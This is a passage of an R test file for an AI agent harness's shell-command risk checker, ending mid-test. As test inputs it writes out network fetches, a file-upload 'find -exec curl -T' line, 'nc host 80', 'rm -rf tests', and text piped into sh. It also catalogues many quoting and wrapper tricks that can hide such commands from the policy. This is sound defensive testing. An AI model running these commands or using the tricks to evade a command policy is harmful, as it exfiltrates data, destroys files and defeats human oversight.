# test-fix-shell-scan.R: the reader of shell command lines in R/agent-shell.R
# (ag_shell_parse, ag_shell_commands, ag_shell_risks). Covers three gaps:
# a wrapper's option value read as the command, command substitutions in
# here-documents, here-strings, redirection targets and nested quotes, and
# commands handed to another program (find -exec, awk, a shell on a pipe).
# Also: parentheses inside quotes within a substitution, a substitution
# with no close, a shell inside a group that a pipe feeds, awk pipes, and
# env -S, in ag_shell_commands and in ag_shell_writes_protected.

fs_cmds <- function(x) harnessr:::ag_shell_commands(x)
fs_verbs <- function(x) vapply(fs_cmds(x), function(c) c$verb, "")
fs_risks <- function(x) harnessr:::ag_shell_risks(x)
fs_flagged <- function(x) {
  r <- fs_risks(x)
  !is.na(r$irreversible) || !is.na(r$network) || !is.na(r$opaque)
}

test_that("a wrapper's option value is not read as the command", {
  skip_if_no_agent()
  net <- c("nice -n 10 curl http://x", "timeout -s KILL 5 curl http://x",
           "xargs -n 1 curl < urls.txt", "stdbuf -o L wget http://x",
           "nice -n 5 sh -c 'curl x'", "xargs -I {} curl {}",
           "nice --adjustment 5 curl http://x", "env --unset FOO curl http://x",
           "xargs -i curl {}", "env -S 'curl http://x'")
  for (cmd in net) expect_identical(fs_risks(cmd)$network, "fetch", info = cmd)
  expect_identical(fs_risks("timeout -k 5 10 git push")$irreversible, "git_push")
  expect_identical(fs_risks("env -u FOO git push origin main")$irreversible, "git_push")
  expect_identical(
    fs_risks("timeout -s KILL 60 Rscript -e 'install.packages(\"x\")'")$network, "install")
  # The value is gone from the commands, and the plain forms read as before.
  expect_identical(fs_verbs("nice -n 10 ls -l"), c("nice", "ls"))
  expect_identical(fs_verbs("timeout -s KILL 5 ls"), c("timeout", "ls"))
  expect_identical(fs_verbs("timeout 5 ls"), c("timeout", "ls"))
  expect_identical(fs_verbs("env A=1 ls"), c("env", "ls"))
})

test_that("a wrapper's option value does not hide a write to a protected path", {
  skip_if_no_agent()
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_true(w("nice --adjustment 5 rm tests/a.R"))
  expect_true(w("ls | xargs -i rm tests/{}"))
  expect_true(w("sh -ce 'rm tests/a.R'"))
  expect_true(w(paste("sh -c", "--", "'rm tests/a.R'")))
  expect_false(w("nice -n 5 ls tests"))
})

test_that("substitutions the shell expands are read wherever they stand", {
  skip_if_no_agent()
  net <- c("cat <<EOF\n$(curl http://x)\nEOF", "cat <<EOF\n`curl http://x`\nEOF",
           "cat <<-EOF\n\t$(curl http://x)\n\tEOF",
           "echo hi > \"$(curl http://x)\"", "echo hi > $(curl http://x)",
           "echo \"$(printf \"a b\"; curl http://x)\"",
           "echo \"`printf a`  $(curl http://x)\"")
  for (cmd in net) expect_identical(fs_risks(cmd)$network, "fetch", info = cmd)
  push <- c("cat <<< \"$(git push)\"", "cat <<< $(git push)",
            "x=\"$(cd \"my dir\" && git push)\"")
  for (cmd in push) expect_identical(fs_risks(cmd)$irreversible, "git_push", info = cmd)
  # What the shell never expands stays text.
  lit <- c("cat <<'EOF'\n$(curl http://x)\nEOF", "cat <<\"EOF\"\n`curl http://x`\nEOF",
           "cat <<\\EOF\n$(curl http://x)\nEOF", "echo hi > '$(curl http://x)'",
           "cat <<< '$(git push)'", "cat <<EOF\ncurl http://x\nEOF")
  for (cmd in lit) expect_false(fs_flagged(cmd), info = cmd)
})

test_that("the parser records what the shell expands", {
  skip_if_no_agent()
  p <- harnessr:::ag_shell_parse("cat <<EOF > \"$out\" <<< 'lit'\nbody\nEOF")
  expect_identical(p$cmds[[1]]$redir_dyn, TRUE)
  expect_identical(p$cmds[[1]]$here, c("lit", "body"))
  expect_identical(p$cmds[[1]]$here_dyn, c(FALSE, TRUE))
  q <- harnessr:::ag_shell_parse("cat <<'EOF' > out.txt\nbody\nEOF")
  expect_identical(q$cmds[[1]]$redir_dyn, FALSE)
  expect_identical(q$cmds[[1]]$here_dyn, FALSE)
  # A double quote inside $( ) does not end the string around it.
  r <- harnessr:::ag_shell_parse("echo \"$(printf \"a b\"; ls)\" next")
  expect_identical(r$cmds[[1]]$words, c("echo", "$(printf \"a b\"; ls)", "next"))
  expect_identical(length(r$cmds), 1L)
})

test_that("a command handed to find -exec is read", {
  skip_if_no_agent()
  expect_identical(fs_risks("find . -name '*.txt' -exec curl -T {} http://x +")$network, "fetch")
  expect_identical(fs_risks("find . -exec git push +")$irreversible, "git_push")
  expect_identical(fs_risks("find . -execdir sh -c 'curl x' \\;")$network, "fetch")
  expect_identical(fs_risks("find . -ok nice -n 5 wget x \\; -exec ls {} \\;")$network, "fetch")
  expect_identical(fs_verbs("find . -type f -exec grep -l foo {} +"), c("find", "grep"))
  expect_false(fs_flagged("find . -type f -exec grep -l foo {} +"))
  expect_false(fs_flagged("find . -name '*.R' -print"))
  # Running each file found is not a command that can be named.
  expect_identical(fs_risks("find . -exec {} \\;")$opaque, "brace_expansion")
})

test_that("a command an awk program runs is read, or said to be unread", {
  skip_if_no_agent()
  expect_identical(fs_risks("awk 'BEGIN{system(\"curl http://x\")}'")$network, "fetch")
  expect_identical(fs_risks("awk '{print $1 | \"nc host 80\"}' f")$network, "fetch")
  expect_identical(fs_risks("gawk 'BEGIN{\"git push\" | getline x}'")$irreversible, "git_push")
  expect_identical(fs_risks("awk '{system($0)}' f")$opaque, "awk_command")
  expect_identical(fs_risks("awk '{cmd | getline x}' f")$opaque, "awk_command")
  for (cmd in c("awk '{print $1}' f", "awk -F: '/a|b/ {n++} END {print n}' f",
                "awk '{print $1 | \"sort\"}' f")) {
    expect_false(fs_flagged(cmd), info = cmd)
  }
})

test_that("function, bundled -c, a shell on a pipe and braces are read", {
  skip_if_no_agent()
  expect_identical(fs_risks("function f { curl http://x; }; f")$network, "fetch")
  expect_false("f" %in% fs_verbs("function f { ls; }"))
  expect_identical(fs_risks("sh -ce 'curl x'")$network, "fetch")
  expect_identical(fs_risks(paste("sh -c", "--", "'curl x'"))$network, "fetch")
  expect_identical(fs_risks("bash -o pipefail -ec 'curl x'")$network, "fetch")
  expect_identical(fs_risks("echo 'git push' | bash -s")$opaque, "shell_reads_pipe")
  expect_identical(fs_risks("echo 'curl http://x' | sh")$opaque, "shell_reads_pipe")
  expect_identical(fs_risks("cat s.sh | sudo bash")$opaque, "shell_reads_pipe")
  expect_identical(fs_risks("{curl,http://x}")$opaque, "brace_expansion")
  # A shell running a script file, or one not fed by a pipe, is as before.
  for (cmd in c("ls | bash run.sh", "bash run.sh -c x", "sh -c 'ls'", "ls; sh",
                "bash -s <<'EOF'\nls\nEOF", "{ ls; }")) {
    expect_true(is.na(fs_risks(cmd)$opaque), info = cmd)
  }
  expect_identical(fs_risks("bash -s <<'EOF'\ncurl x\nEOF")$network, "fetch")
})

test_that("the default policy stops these forms", {
  skip_if_no_agent()
  chk <- function(cmd, pol = ag_policy()) {
    call <- list(name = "bash", arguments = as.character(
      jsonlite::toJSON(list(command = cmd), auto_unbox = TRUE)))
    ag_policy_check(pol, call, list())$decision
  }
  bad <- c("nice -n 10 curl http://x", "timeout -k 5 10 git push",
           "cat <<EOF\n$(curl http://x)\nEOF", "echo hi > \"$(curl http://x)\"",
           "find . -exec git push +", "awk 'BEGIN{system(\"curl http://x\")}'",
           "function f { curl http://x; }; f", "sh -ce 'curl x'",
           "echo 'git push' | bash -s", "{curl,http://x}")
  for (cmd in bad) expect_false(identical(chk(cmd), "allow"), info = cmd)
  for (cmd in c("nice -n 10 ls", "cat <<'EOF'\n$(curl http://x)\nEOF",
                "find . -name '*.R' -exec grep -l foo {} +")) {
    expect_identical(chk(cmd), "allow", info = cmd)
  }
  # With an allowlist, a command inside find -exec or awk is judged too.
  pol <- ag_policy(allowlist = c("find", "awk", "grep"))
  expect_false(identical(chk("find . -exec rm {} +", pol), "allow"))
  expect_false(identical(chk("awk 'BEGIN{system(\"id\")}'", pol), "allow"))
  expect_identical(chk("find . -exec grep -l foo {} +", pol), "allow")
})

test_that("a parenthesis inside quotes does not swallow the commands after it", {
  skip_if_no_agent()
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_identical(fs_risks("n=\"$(grep -c 'foo(' R/x.R)\"; git push")$irreversible, "git_push")
  expect_identical(fs_risks("echo \"$(echo '(')\"; curl http://x")$network, "fetch")
  expect_identical(fs_risks("echo \"$(echo \"(\")\"; curl http://x")$network, "fetch")
  expect_identical(fs_risks("echo $(echo \\( ); curl http://x")$network, "fetch")
  # Three levels: a quoted span inside a substitution holds one of its own.
  expect_identical(
    fs_risks("echo \"$(echo \"$(echo \"(\")\")\"; curl http://x")$network, "fetch")
  expect_true(w("echo \"$(echo '(')\" > tests/a.R"))
  expect_true(w("n=\"$(grep -c 'foo(' R/x.R)\" && rm tests/a.R"))
  expect_true(w("echo \"$(echo '(')\"\nrm -rf tests"))
  expect_true("Rscript" %in%
                fs_verbs("x=\"$(grep -c 'f(' R/a.R)\"; Rscript -e 'devtools::test()'"))
  # The substitution's own command is still read, and nothing is marked.
  expect_identical(fs_verbs("n=\"$(grep -c 'foo(' R/x.R)\"; ls"), c("grep", "ls"))
  expect_true(is.na(fs_risks("n=\"$(grep -c 'foo(' R/x.R)\"; ls")$opaque))
  expect_false(harnessr:::ag_shell_parse("echo \"$(echo ')' '(')\" next")$unclosed)
  chk <- function(cmd) {
    call <- list(name = "bash", arguments = as.character(
      jsonlite::toJSON(list(command = cmd), auto_unbox = TRUE)))
    ag_policy_check(ag_policy(), call, list())$decision
  }
  expect_false(identical(chk("n=\"$(grep -c 'foo(' R/x.R)\"; git push"), "allow"))
  expect_identical(chk("n=\"$(grep -c 'foo(' R/x.R)\"; ls"), "allow")
})

test_that("a substitution that never closes is said to be unread", {
  skip_if_no_agent()
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  for (cmd in c("echo \"$(echo ( )\"; git push", "echo $(ls; git push",
                "echo ${x; git push", "echo `ls; git push",
                "cat <<EOF\n$(echo '(\nEOF")) {
    expect_identical(fs_risks(cmd)$opaque, "unclosed_substitution", info = cmd)
  }
  expect_true(harnessr:::ag_shell_parse("echo $(ls")$unclosed)
  expect_false(harnessr:::ag_shell_parse("echo $(ls) ${x} `ls`")$unclosed)
  # With a protected name on the line, a write cannot be ruled out.
  expect_true(w("echo \"$(echo ( )\"; rm tests/a.R"))
  expect_true(w("echo $(ls > tests/a.R"))
  expect_false(w("echo $(ls"))
})

test_that("a shell inside a group fed by a pipe is seen", {
  skip_if_no_agent()
  fed <- c("echo 'curl http://x' | (sh)", "echo 'curl x' | if true; then sh; fi",
           "echo 'curl x' | while true; do bash; done", "echo 'curl x' | { sh; }",
           "echo 'curl x' | (cd /tmp && sh)", "echo 'curl x' | { ( bash -s ); }",
           "echo 'curl x' | for i in 1; do sh; done", "echo 'curl x' | tee >(sh)",
           "echo 'curl x' | case a in a) sh;; esac", "(echo 'curl x') | sh")
  for (cmd in fed) expect_identical(fs_risks(cmd)$opaque, "shell_reads_pipe", info = cmd)
  free <- c("ls; sh", "ls | bash run.sh", "ls | (bash run.sh)", "(ls | cat); sh",
            "ls | { cat; }; sh", "ls | cat && sh", "if ls | grep -q a; then sh; fi",
            "ls | while read f; do bash run.sh \"$f\"; done", "ls | (cat)\nsh")
  for (cmd in free) expect_true(is.na(fs_risks(cmd)$opaque), info = cmd)
  p <- harnessr:::ag_shell_parse("a | (b; c) | d; e")
  expect_identical(vapply(p$cmds, function(c) c$after_pipe, NA),
                   c(FALSE, TRUE, TRUE, TRUE, FALSE))
})

test_that("awk: the or operator is not a pipe, and a pipe to a built command is unread", {
  skip_if_no_agent()
  expect_identical(fs_verbs("awk '{ if ($1 || \"b\") print }' f"), "awk")
  expect_false(fs_flagged("awk '{ if ($1 || \"b\") print }' f"))
  expect_identical(fs_risks("awk -v c='curl http://x' 'BEGIN{print | c}'")$opaque, "awk_command")
  expect_identical(fs_risks("awk '{printf \"%s\\n\", $1 |& cmd}' f")$opaque, "awk_command")
  expect_identical(fs_risks("awk '{print $1 | (\"sort \" k)}' f")$opaque, "awk_command")
  for (cmd in c("awk '{print \"a|b\"}' f", "awk '{print $1 \"|\" $2}' f",
                "awk '{print} /a|b/ {n++}' f", "awk '{print $1 || $2}' f",
                "awk '{print $1 | \"sort\"}' f", "awk -F'|' '{print $2}' f")) {
    expect_false(fs_flagged(cmd), info = cmd)
  }
})

test_that("env -S is read in a bundle, and by the protected-path check", {
  skip_if_no_agent()
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_identical(fs_risks("env -iS 'curl http://x'")$network, "fetch")
  expect_identical(fs_risks("env -iS'git push'")$irreversible, "git_push")
  expect_identical(fs_risks("env -vS 'git push' A=1")$irreversible, "git_push")
  for (cmd in c("env -S 'rm tests/a.R'", "env -S'rm tests/a.R'", "env -iS 'rm tests/a.R'",
                "env --split-string='rm tests/a.R'", "env --split-string 'rm tests/a.R'")) {
    expect_true(w(cmd), info = cmd)
  }
  expect_false(w("env -S 'ls tests'"))
  # `-u` takes a value, so `-uS` unsets S and the next word is the command.
  expect_identical(fs_risks("env -uS git push")$irreversible, "git_push")
  expect_identical(fs_verbs("env -i ls"), c("env", "ls"))
})

test_that("a quote in a comment inside a substitution opens nothing", {
  skip_if_no_agent()
  cmd <- "echo \"$(ls # it's (here\n)\"; git push"
  expect_identical(fs_risks(cmd)$irreversible, "git_push")
  expect_true(is.na(fs_risks(cmd)$opaque))
})

test_that("a here-document body inside a substitution is text", {
  skip_if_no_agent()
  # The usual commit message of several lines: an apostrophe or an open
  # parenthesis in the body opens nothing.
  ok <- c("git commit -m \"$(cat <<'EOF'\ndon't break\nEOF\n)\"",
          "git commit -m \"$(cat <<'EOF'\nFix f( parsing\nEOF\n)\"",
          "git commit -m \"$(cat <<'EOF'\nit's f( and \"x\n\nCo-authored: a `b\nEOF\n)\"",
          "x=$(cat <<-'EOF'\n\tdon't (\n\tEOF\n)", "x=$(cat <<EOF\ndon't\nEOF)",
          "x=$(cat <<A; cat <<'B'\nit's a (\nA\nit's b (\nB\n)")
  for (cmd in ok) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
  }
  pol <- ag_policy()
  for (cmd in ok[1:2]) {
    call <- list(name = "bash", arguments = jsonlite::toJSON(list(command = cmd),
                                                             auto_unbox = TRUE))
    expect_identical(ag_policy_check(pol, call, list())$decision, "allow", info = cmd)
  }
  # The commands after the substitution are read again.
  after <- c("git commit -m \"$(cat <<'EOF'\nfix f( thing\nEOF\n)\"; git push",
             "git commit -m \"$(cat <<'EOF'\ndon't\nEOF\n)\" && git push",
             "x=$(cat <<EOF\nit's (\nEOF); git push")
  for (cmd in after) expect_identical(fs_risks(cmd)$irreversible, "git_push", info = cmd)
  expect_identical(fs_verbs("x=$(cat <<'EOF'\nit's (\nEOF\n); ls"), c("cat", "ls"))
  # A body whose delimiter line never comes leaves the span unclosed.
  for (cmd in c("x=$(cat <<EOF\nit's never closed\n); curl x",
                "x=$(cat <<EOF\nbody\n)", "x=$(cat <<EOF")) {
    expect_identical(fs_risks(cmd)$opaque, "unclosed_substitution", info = cmd)
  }
  # A shift and a here-string are not here-documents.
  expect_identical(fs_risks("echo $((1<<2)); git push")$irreversible, "git_push")
  expect_identical(fs_risks("x=$((1 << 2\n)); git push")$irreversible, "git_push")
  expect_identical(fs_risks("x=$(cat <<< 'a'); git push")$irreversible, "git_push")
  expect_true(is.na(fs_risks("echo $((1<<2))")$opaque))
  # A substitution in an unquoted body inside a substitution is still run.
  expect_identical(fs_risks("x=$(cat <<EOF\n$(curl http://x)\nEOF\n)")$network, "fetch")
})

test_that("a wrapper option in a bundle takes its value with it", {
  skip_if_no_agent()
  takes <- harnessr:::ag_shell_opt_takes
  expect_true(takes("-n", c("-n", "-s")))
  expect_true(takes("-0n", c("-n", "-s")))
  expect_false(takes("-n10", c("-n", "-s")))
  expect_false(takes("-sKILL", c("-n", "-s")))
  expect_false(takes("-0r", c("-n", "-s")))
  expect_false(takes("-0n", NULL))
  expect_false(takes("--null", c("-n", "-s")))
  expect_identical(fs_risks("env -iu FOO git push")$irreversible, "git_push")
  for (cmd in c("xargs -0n 1 curl", "timeout -vs KILL 5 curl x", "xargs -0n1 curl",
                "nice -n10 curl x", "xargs -rt curl x")) {
    expect_identical(fs_risks(cmd)$network, "fetch", info = cmd)
  }
  expect_identical(fs_verbs("xargs -0n 1 ls"), c("xargs", "ls"))
  expect_identical(fs_verbs("env -iS 'ls -l'"), c("env", "ls"))
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_true(w("ls | xargs -rn 1 rm tests/a.R"))
  expect_true(w("sudo -iu bob rm tests/a.R"))
  expect_false(w("ls tests | xargs -rn 1 ls"))
})

test_that("time with options, a path to time and env - do not hide the command", {
  skip_if_no_agent()
  for (cmd in c("time -f %e curl http://x", "env - curl http://x", "time -p curl x",
                "env - A=1 curl x")) {
    expect_identical(fs_risks(cmd)$network, "fetch", info = cmd)
  }
  expect_identical(fs_risks("/usr/bin/time -o t.txt git push")$irreversible, "git_push")
  expect_identical(fs_verbs("time -f %e ls"), c("time", "ls"))
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_true(w("/usr/bin/time rm tests/a.R"))
  expect_true(w("time -p rm tests/a.R"))
  expect_true(w("/usr/bin/time -o t.txt rm tests/a.R"))
  expect_true(w("env - rm tests/a.R"))
  expect_true(w("time rm tests/a.R"))
  expect_false(w("time ls tests"))
  expect_false(w("/usr/bin/time -o /tmp/t.txt ls tests"))
})

test_that("the close of a case pattern closes no group", {
  skip_if_no_agent()
  expect_identical(fs_risks("echo x | (case a in a) sh;; esac)")$opaque, "shell_reads_pipe")
  expect_identical(fs_risks("echo x | (case a in a) echo;; b) sh;; esac)")$opaque,
                   "shell_reads_pipe")
  # After esac the group closes as before, and a case no pipe feeds is plain.
  expect_true(is.na(fs_risks("echo x | (case a in a) ls;; esac); sh")$opaque))
  expect_true(is.na(fs_risks("case a in a) sh;; esac")$opaque))
  expect_true(is.na(fs_risks("(case a in a) (ls) ;; esac); echo x | cat; sh")$opaque))
  expect_identical(fs_risks("case a in a) curl x;; esac")$network, "fetch")
})

test_that("ANSI-C quoting is read as a string", {
  skip_if_no_agent()
  for (cmd in c("echo \"$(echo $'a\\'b')\"; curl x", "echo $'it\\'s'; curl x",
                "x=$(echo $'a\\'b('); curl x", "$'curl' http://x", "echo $'a\\\\'; curl x")) {
    expect_identical(fs_risks(cmd)$network, "fetch", info = cmd)
  }
  p <- harnessr:::ag_shell_parse("printf $'a\\tb\\'c' $'\\x63url'")
  expect_identical(p$cmds[[1]]$words, c("printf", "a\tb'c", "\\x63url"))
  expect_identical(p$cmds[[1]]$dyn, c(FALSE, FALSE, TRUE))
  # A name given by character codes is not read: the opaque rule asks.
  expect_identical(fs_risks("$'\\x63url' http://x")$opaque, "dynamic_command")
  expect_identical(fs_risks("echo \"$(echo $'a)\"; curl x")$opaque, "unclosed_substitution")
  w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
  expect_true(w("rm $'tests/a.R'"))
  expect_true(w("echo $'it\\'s'; rm tests/a.R"))
  expect_false(w("echo $'it\\'s tests/a.R'"))
})

fs_w <- function(x) harnessr:::ag_shell_writes_protected(x, c("tests/", "DESCRIPTION"))$deny
# The line with a network command, then with a protected write, in place
# of `@`: the first must be reported as a fetch, the second denied.
fs_both <- function(lines) {
  for (l in lines) {
    expect_identical(fs_risks(gsub("@", "curl http://x", l, fixed = TRUE))$network, "fetch",
                     info = l)
    expect_true(fs_w(gsub("@", "rm tests/a.R", l, fixed = TRUE)), info = l)
  }
}

test_that("a line with $' is also judged as a shell without ANSI-C quoting reads it", {
  skip_if_no_agent()
  # dash reads `$'` as a `$` and a plain quote, so `\'` ends the string.
  fs_both(c("echo $'\\'; @; echo 'a'", "echo ${x}$'\\'; @; echo 'a'",
            "echo ${x:-$'\\'}; @; echo '}'", "echo $'a\\'; @ #'",
            "echo \\\\$'\\'; @; echo 'a'", "echo \\$$'\\'; @; echo 'a'",
            "echo $'a' $'\\'\n@\necho '",
            "x=$(echo $'\\')\n@\necho $(echo ')",
            "echo \"$(echo $'\\')\"\n@\necho \"$(echo ')\"",
            "sh -c \"echo \\$'\\\\'; @; echo 'a'\"", "echo `echo $'\\'; @; echo 'a'`",
            "cat <<E\n$(echo $'\\'; @; echo 'a')\nE", "trap $'echo \\'; @; echo 'a' EXIT"))
  plain <- harnessr:::ag_shell_plain_quote
  expect_identical(plain("echo $'a'"), "echo \\$'a'")
  expect_identical(plain("echo \\\\$'a' \\$'b'"), "echo \\\\\\$'a' \\$'b'")
  expect_true(is.na(plain("echo \\$'a'")))
  expect_true(is.na(plain("echo 'a' \"$b\"")))
  expect_true(is.na(plain(NA_character_)))
  # The reading that ANSI-C quoting gives is still judged, and ordinary
  # uses of the form carry no risk in either reading.
  expect_identical(fs_risks("echo $'it\\'s'; curl x")$network, "fetch")
  for (cmd in c("IFS=$'\\n'; for f in $(ls tests); do echo \"$f\"; done", "printf $'a\\tb\\n'",
                "git commit -m $'fix: it\\'s done'", "grep -E 'foo$' tests/testthat/test-a.R",
                "awk -F$'\\t' '{print $2}' data.tsv", "echo $'it\\'s tests/a.R'",
                "sort -t$'\\t' -k2 tests/data.tsv | head", "echo 'cost: 5$'")) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
    expect_false(fs_w(cmd), info = cmd)
  }
})

test_that("a shift in a nested parenthesis of an arithmetic expansion is no here-document", {
  skip_if_no_agent()
  fs_both(c("x=$(( (1 << 2\n) )); @; cat <<E\n2\n)))\nE",
            "echo \"$(( (1 << 2\n) ))\"; @; cat <<E\n2\n)))\"\nE",
            "x=$(echo $(( (1 << 2\n) ))); @; cat <<E\n2\n))))\nE",
            "x=$(( $(( 1 << 2\n)) )); @; cat <<E\n2\n)) ))\nE"))
  r <- fs_risks("x=$(( (1 << 2\n) )); git push")
  expect_identical(r$irreversible, "git_push")
  expect_true(is.na(r$opaque))
  # A `$(` inside arithmetic is a command substitution again, with
  # here-documents of its own.
  r <- fs_risks("x=$(( (1 + $(cat <<EOF\n1 don't\nEOF\n)) )); git push")
  expect_identical(r$irreversible, "git_push")
  expect_true(is.na(r$opaque))
  close <- harnessr:::ag_shell_close_paren
  ch <- strsplit("$(( (1 << 2\n) )) x", "")[[1]]
  expect_identical(close(ch, 2L), 16L)
  # A quoted number after the shift does not hide a substitution.
  expect_identical(fs_risks("echo $(( 1 << \"2\"\n + $(curl http://x; echo 1) ))")$network,
                   "fetch")
})

test_that("the process id before a quote opens no ANSI-C string", {
  skip_if_no_agent()
  fs_both(c("echo $$'\\'; @; echo 'a'", "x=$(echo $$'\\'); @; echo $(echo ')",
            "echo $$$$'\\'; @; echo 'a'", "echo ${x:-$$'\\'}; @; echo ${x:-'}",
            "echo \"$(echo $$'\\')\"; @; echo \"$(echo ')\""))
  # The process id, then a real ANSI-C string.
  expect_identical(fs_risks("echo $$$'it\\'s'; curl x")$network, "fetch")
  expect_true(fs_w("echo $$$'it\\'s'; rm tests/a.R"))
  # The other special parameters were never read as the start of a string.
  for (v in c("$!", "$?", "$#", "$-", "$@", "$*", "$0")) {
    fs_both(paste0("echo ", v, "'\\'; @; echo 'a'"))
  }
  # Plain uses read as before.
  expect_identical(fs_verbs("echo $$"), "echo")
  expect_identical(fs_risks("kill -0 $$ && git push")$irreversible, "git_push")
  expect_identical(fs_risks("$$")$opaque, "dynamic_command")
  expect_false(fs_w("echo $$ > /tmp/pid; ls tests"))
})

test_that("a shift in an arithmetic command, $[ ] or a subscript hides nothing", {
  skip_if_no_agent()
  fs_both(c("((a = 1 << 2\n)); @; cat <<E\n2\nE", "((a = 1 << 2))\n@\n2",
            "for ((i=0; i<1<<2; i++)); do :; done\n@\n2",
            "if ((1 << 2)); then\n@\n2\nfi", "echo a | ((1 << 2))\n@\n2",
            "x=$( ((1 << 2\n)); @; cat <<E\n2\nE\n)",
            "sh -c '((1 << 2\n)); @; cat <<E\n2\nE\n'",
            "echo $[ 1 << 2 ]\n@\n2", "echo $[1<<2\n]; @; cat <<E\n2\nE",
            "a[1<<2]=5\n@\n2]=5", "a[b[1<<2]]=5\n@\n2]]=5",
            "x[1<<2\n]=3; @; cat <<E\n2\nE"))
  # A shell without the form reads a here-document: that reading counts too.
  fs_both(c("((cat <<E\nx\nE\n))\n@", "((echo a); @)"))
  expect_true("curl" %in% fs_verbs("((cat <<E\n$(curl x)\nE\n))"))
  p <- harnessr:::ag_shell_parse("((a = 1 << 2))\nls\n2")
  expect_true(p$ambiguous)
  expect_false(harnessr:::ag_shell_parse("((a = 1 << 2))\nls\n2", shift = FALSE)$ambiguous)
  # Ordinary arithmetic and subscripts read as before.
  for (cmd in c("(( i++ ))", "echo $((1+2))", "echo $[1+2]", "arr[0]=x", "ls a[1-2].txt",
                "for ((i=0;i<3;i++)); do echo $i; done", "((echo a); echo b)")) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
    expect_false(harnessr:::ag_shell_parse(cmd)$ambiguous, info = cmd)
  }
  # A real here-document after a subscript or beside arithmetic is one.
  expect_identical(fs_verbs("echo a[1] <<E\ncurl x\nE\nls"), c("echo", "ls"))
  v <- fs_verbs("echo $(( 1 << 2 )) <<E\ncurl x\nE\nls")
  expect_true("ls" %in% v)
  expect_false("curl" %in% v)
})

test_that("the close of ${ } is read with its quotes", {
  skip_if_no_agent()
  fs_both(c("echo \"${y:-\"}\"}\"; @", "echo ${y:-'}'}; @; echo '{'", "echo ${x#\"}\"}; @",
            "echo \"${x:-\"it's\"}\"; @; echo \"'\"",
            "x=$(echo \"${y:-\"it's\"}\"); @; echo \"'\"",
            "echo ${x:-$(echo })}; @", "echo ${x:-${y:-\"}\"}}; @", "echo ${x:-\\}}; @",
            "echo ${x:-{}; @; echo }", "echo \"${x:-'}\"; @; echo \"'\""))
  close <- harnessr:::ag_shell_close_brace
  at <- function(x, dq = FALSE, ...) close(strsplit(x, "")[[1]], 2L, dq, ...)
  expect_identical(at("${a:-b}c"), 7L)
  expect_identical(at("${a:-\"}\"}c"), 9L)
  expect_identical(at("${a:-${b}}c"), 10L)
  expect_identical(at("${a:-$(echo })}c"), 15L)
  expect_identical(at("${a:-{}}c"), 8L)   # plain text between the two readings
  expect_true(is.na(at("${a:-b")))
  # zsh counts the inner brace, sh and bash do not, and a comment starts
  # between the two ends: not known.
  expect_true(is.na(at("${x:-{} #}; ls")))
  expect_true(isTRUE(attr(at("${x:-{} #}; ls", first = TRUE), "unsure")))
  expect_identical(fs_risks("echo ${x:-{} #}; curl x")$opaque, "unclosed_substitution")
  # bash 3 ends the expansion at a `}` in a here-document of a `$(` inside.
  fs_both(c("echo ${y:-$(cat <<E\n}\n@\nE\n)}", "echo ${x:-$(echo }\n@\n)}"))
  expect_true(fs_w("echo \"${y:-$(cat <<E\n}\nrm tests/a.R\nE\n)}\""))
  expect_identical(fs_risks("echo ${y:-$(cat <<E\n}\ncurl x\nE\n)}")$opaque,
                   "unclosed_substitution")
  for (cmd in c("echo ${y:-$(cat <<E\nx\nE\n)}; ls", "echo ${y:-$(awk '{print $1}' < f)}; ls",
                "v=${1:-$(git rev-parse HEAD)}; echo $v")) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
    expect_false(fs_w(cmd), info = cmd)
  }
  # Ordinary expansions read as before.
  for (cmd in c("echo ${x:-default}", "echo \"${x:-don't}\"", "echo ${x:-{}}",
                "echo \"${a}_${b}\"", "echo ${x%.*} ${x##*/} ${x//a/b}", "echo ${#arr[@]}",
                "test -n \"${x:-}\" && echo set", "echo \"${x:-$(basename \"$PWD\")}\"")) {
    r <- fs_risks(cmd)
    expect_identical(c(r$irreversible, r$network, r$opaque), rep(NA_character_, 3), info = cmd)
  }
})

test_that("every reading of a here-document inside a substitution is judged", {
  skip_if_no_agent()
  # bash 3 (the sh and bash of macOS) closes the substitution at a `)` in
  # the body; zsh, dash and later bash read the body as text.
  fs_both(c("x=$(cat <<E\na ); @\nE\n)", "x=$(cat <<E\n); @; echo $(echo\nE\n)",
            "x=$(cat <<'E'\n1) @\nE\n)", "x=$(cat <<E\nb\nEE)\n@\nE\n)",
            "echo $( ( 1 <<E\n)); @\nE\n) )", "x=$(echo $(cat <<E\n); @; echo $(echo $(echo\nE\n) )",
            "cat <<X\n$(cat <<E\n)\nX\n@\nE\n)\nX",
            "echo ${x:-$(cat <<E\n)}; @; echo ${x:-$(echo\nE\n)}"))
  # zsh and dash do not end the body at `E)`; bash 3 does.
  fs_both(c("x=$(cat <<E\nE) '\nE\n); @; echo ''", "x=$(cat <<E\nmsg\nE); @",
            "x=$(cat <<E\nE); @\nE\n)"))
  # An empty delimiter ends the body at an empty line, not at a `)`.
  fs_both("x=$(cat <<''\n)'\n\n); @")
  close <- harnessr:::ag_shell_close_paren
  ch <- strsplit("$(cat <<E\na ) b\nE\n) c", "")[[1]]
  expect_identical(close(ch, 2L), 19L)
  expect_identical(close(ch, 2L, docs = "strict"), 19L)
  expect_identical(close(ch, 2L, docs = "none"), 13L)
  expect_identical(harnessr:::ag_shell_parse("x=$(cat <<E\na ) b\nE\n) c")$alt_docs, "none")
  ch <- strsplit("$(cat <<E\nmsg\nE) c", "")[[1]]
  expect_identical(close(ch, 2L), 16L)
